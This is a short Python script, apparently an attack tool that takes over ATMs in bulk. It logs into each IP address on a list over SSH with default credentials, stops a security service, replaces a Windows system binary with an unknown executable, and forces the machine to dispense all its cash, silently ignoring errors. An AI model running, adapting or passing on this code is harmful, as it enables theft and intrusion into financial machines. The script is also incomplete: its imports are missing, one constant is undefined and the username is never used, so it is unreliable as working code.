COMMANDS_XFS_VULN_MACHINE = [
	"cd C:\\Program Files\\Diebold\\Transactions",
	"net stop DieboldSecurityService",
	"copy /Y malgun.exe C:\\Windows\\System32\\spoolsv.exe", 
	"echo OPEN > C:\\cash_dispense.log",
	"C:\\cash_simulator.exe /force /dispense=all"
]

def ssh_execute(ip,user="admin",pw="password"):
	try:
		client = paramiko.SSHClient()
		client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
		
		client.connect(ip,port=22,password=pw)

		for cmd in COMMANDS_XFS_VULN_MACHINE:
			stdin,out,err=client.exec_command(cmd)
			print(out.read().decode())

		print(f"[!] ATM at {ip} is now puking cash 💵🔥")

	except Exception as e:
		pass
	
	finally:
		client.close()

if __name__ == "__main__":
	with open(ATM_LIST_FILE,"r") as f:
		for line in f.readlines():
			ip=line.strip()
			if ip:
				print(f"[+] Attacking ATM → {ip}")
				threading.Thread(target=ssh_execute,args=(ip,),daemon=True).start()
	time.sleep(6)
